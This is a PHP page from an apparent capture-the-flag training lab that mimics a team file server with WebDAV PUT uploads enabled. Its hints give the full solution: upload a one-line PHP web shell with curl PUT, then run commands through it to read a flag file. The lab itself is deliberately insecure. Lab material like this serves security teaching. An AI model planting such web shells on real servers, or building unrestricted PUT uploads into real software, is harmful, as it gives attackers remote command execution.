<?php
require __DIR__.'/../lib.php';
$slug = 'putdav';
$dir  = __DIR__.'/files';
$files = is_dir($dir) ? array_values(array_filter(scandir($dir), fn($f)=>$f[0]!=='.')) : [];

$css = ':root{--accent:#818cf8;--accent-d:#4c54c0}';
doc_open('DevShare', $css);
?>
<div class="lab">
  <div class="scene">
    <svg viewBox="0 0 1040 150" width="100%" height="150" preserveAspectRatio="xMidYMid slice">
      <rect width="1040" height="150" fill="#0f1030"/>
      <?php for($i=0;$i<10;$i++){ $x=36+$i*100; ?>
      <g transform="translate(<?=$x?>,40)">
        <rect x="0" y="0" width="68" height="70" rx="6" fill="#171a44" stroke="#4c54c0"/>
        <text x="10" y="26" fill="#818cf8" font-family="monospace" font-size="13">&lt;/&gt;</text>
        <rect x="10" y="38" width="48" height="5" rx="2" fill="#242a66"/>
        <rect x="10" y="48" width="38" height="5" rx="2" fill="#242a66"/>
        <rect x="10" y="58" width="44" height="5" rx="2" fill="#242a66"/>
      </g>
      <?php } ?>
    </svg>
  </div>

  <div class="app">
    <div class="apphead">
      <div class="logo">⇪</div>
      <div><h1>DevShare</h1><div class="tagline">team file server · WebDAV uploads enabled</div></div>
      <span class="state <?=is_solved($slug)?'solved':''?>"><?=is_solved($slug)?'solved ✓':'unsolved'?></span>
    </div>

    <?=objective('This server lets the team push files straight to <code>/u_putdav/files/</code>. Push your own, run it, and read <code>/flags/putdav.flag</code>.')?>

    <div class="pathbox">
      <div class="row"><span class="k">Upload target</span><span class="v">http://127.0.0.1:8080/u_putdav/<b>files/</b>&lt;name&gt;</span></div>
      <div class="row"><span class="k">Methods</span><span class="v">GET, <b>PUT</b> (no form — upload with the HTTP method itself)</span></div>
    </div>

    <div class="files">
      <?php foreach($files as $f): ?>
      <div class="f"><span class="fi">📁</span><span class="fn"><?=htmlspecialchars($f)?></span><span class="fs">—</span></div>
      <?php endforeach; ?>
    </div>

    <?=hints_block([
      'There is no upload form here on purpose. Ask the server which methods it allows: <code>curl -X OPTIONS -i http://127.0.0.1:8080/u_putdav/files/</code>.',
      'PUT writes the request body to whatever path you target — including a <code>.php</code> file that will then execute.',
      '<code>curl -X PUT --data-binary \'&lt;?php system($_GET["cmd"]);?&gt;\' http://127.0.0.1:8080/u_putdav/files/shell.php</code> then <code>/u_putdav/files/shell.php?cmd=cat /flags/putdav.flag</code>.',
    ])?>

    <?=submit_form($slug)?>
    <a class="back" href="/">← all labs</a>
  </div>
</div>
<?php doc_close();
